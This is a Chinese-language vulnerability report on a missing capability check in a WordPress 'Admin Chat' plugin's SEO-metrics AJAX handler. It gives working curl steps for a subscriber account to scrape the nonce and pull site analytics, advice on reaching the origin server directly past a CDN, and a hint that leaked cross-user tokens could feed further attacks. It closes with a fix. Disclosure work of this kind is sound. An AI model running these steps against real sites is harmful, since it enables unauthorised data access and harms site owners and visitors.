# WordPress Admin Chat 插件 admin_chat_get_seo_metrics 缺失能力校验

## 结论
- 类型：垂直越权（已登录低权用户执行管理端 handler），非未授权开放。
- 根因：handler 只校验 AJAX nonce，未校验 `current_user_can(...)`；
  而 nonce 在任意登录后页面中被明文下发给当前用户，nonce 不构成能力边界。
- 影响：任一 subscriber 可读取站点级运营/SEO 数据面（详见“泄露字段”）。

## 前置条件
1. 目标 WordPress 站点安装 Admin Chat 插件，注册了
   `wp_ajax_admin_chat_get_seo_metrics`（仅登录态，无 `wp_ajax_nopriv_`）。
2. 能获得一个最低权限账号：站点开放 `/register/` 自注册即可，
   账号角色为 `subscriber`、`canManage=false`、`capabilities` 只有 `read`/`level_0`。
3. 不需要任何管理权限、不需要知道其它用户凭据。

## 复现步骤

### 0) 确认角色（自证低权）
访问 profile/后台页，确认回显：
```json
"roles":["subscriber"], "capabilities":{"read":true,"level_0":true}, "canManage":false
```

### 1) 从登录页面抓该 action 的 nonce
nonce 会话绑定、会轮换，每次现取：
```bash
curl -s -b cookies.txt -o pg.html https://<TARGET>/
grep -oE 'admin_chat_get_seo_metrics[^"'"'"'&]*' pg.html
# 命中形如：action=admin_chat_get_seo_metrics&nonce=<12位hex>
```
说明：nonce 出现在前台/后台内联 JS 或表单里，是“页面自取”，
      不需要任何管理接口即可获得 —— 这是本漏洞能成立的关键前提。

### 2) 带 subscriber 会话调用 admin-ajax
```bash
curl -s -m 180 -b cookies.txt -X POST https://<TARGET>/wp-admin/admin-ajax.php \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://<TARGET>' \
  -H 'Referer: https://<TARGET>/' \
  --data 'action=admin_chat_get_seo_metrics&nonce=<nonce>' \
  -o seo.json -w '%{http_code} %{size_download}\n'
```
注意：
- 响应体在数百 KB 量级（实测 335,169B），`most_visited` 一个字段就上千条记录；
- handler 内部同步执行 SEO 聚合/审计，首次冷缓存可能 >60s，**超时设 ≥120~180s 并重试**；
- 站点在 CDN 后时，直连源站（`--noproxy '*' --resolve <domain>:443:<origin_ip>`）
  可避免代理截断大响应。

### 3) 判据
HTTP 200 且 JSON `success:true`，`data` 中含（实测字段名）：
```
total_visitors / active_now / logged_in_count
total_submissions / total_conversion_value / users_with_submissions / conversion_rate
seo_pages_count / seo_organic_keywords
most_visited[]（每页 PV/UV/SEO 审计与运营建议）
top_pages[] / promoted_page_url
seo_audit_in_progress / auto_fix_backend_enabled / debug_range
```
实测样例：`{"success":true,"data":{"total_visitors":954,"active_now":9,"logged_in_count":41,
"total_submissions":16,"total_conversion_value":1602.69,"users_with_submissions":14,
"conversion_rate":34,"seo_pages_count":551,"seo_organic_keywords":171,"most_visited":[928 条],
"promoted_page_url":"/sell-gift-cards-crypto","seo_audit_in_progress":false,
"auto_fix_backend_enabled":true,"debug_range":"<起止时间>"}}`

### 4) 三组必做对照（决定漏洞性质与边界）
| 对照 | 请求 | 期望 | 说明 |
|---|---|---|---|
| 匿名重放 | 同 body，去掉 Cookie | `400` body `0`（8B） | 该 action 未注册 nopriv → 是登录后越权，不是未授权开放 |
| 同家族其它 handler | 同账号 `action=admin_chat_get_counts` | `403 {"success":false,"data":"Forbidden"}` | 同插件其它管理端 action 有真实能力校验，缺口仅此一处，**结论不可推广** |
| nonce 参数名 | `_ajax_nonce=` / `_wpnonce=` | `403 {"data":"invalid_nonce"}` | 正确参数名就是 `nonce` |

## 泄露字段（逐条核对价值）
- 站点经营面：访客总数、当前活跃、登录用户数、提交数、转化金额、转化率、用户转化分布。
- 流量/SEO 面：有机关键词数、渠道占比、逐页 PV/UV、每页 SEO 审计结论与页面级运营建议、
  内推页面 URL（`promoted_page_url`）。
- 后台调度状态：SEO 审计是否进行中、自动修复后端开关、debug 时间窗。
- 附带线索：`most_visited` 等数组里含其他访客访问 URL 中的 64 位 `quote_token`，
  属跨用户令牌泄露线索（可作后续 IDOR/业务对象枚举入口，需另行验证）。

## 失败常见原因排查
1. **响应超时 / 空 body**：冷缓存聚合 >60s，`-m 180` 后重试一次；
2. **400 "0"**：Cookie 缺失/过期（会话掉线），或目标未装该插件（action 未注册）；
3. **403 invalid_nonce**：参数名写错、nonce 跨会话复用、或已过期 —— 用同一会话重取；
4. **200 但 data 结构为空**：多为 SEO 审计数据尚未生成，不是鉴权失败；
5. **被 CDN 截断/502**：改用直连源站 + 正确 Host；
6. 不要因为本 action 通就批量去打 `admin_chat_*` 全家族 —— 见对照 b，
   其它 action 有能力校验，会得到 403 误判为“没漏洞”。

## 修复建议
handler 内补 `current_user_can('manage_options')`（或插件自定义能力），
并且只在实际需要呈现该管理面板的页面向具备该能力的用户下发 nonce。
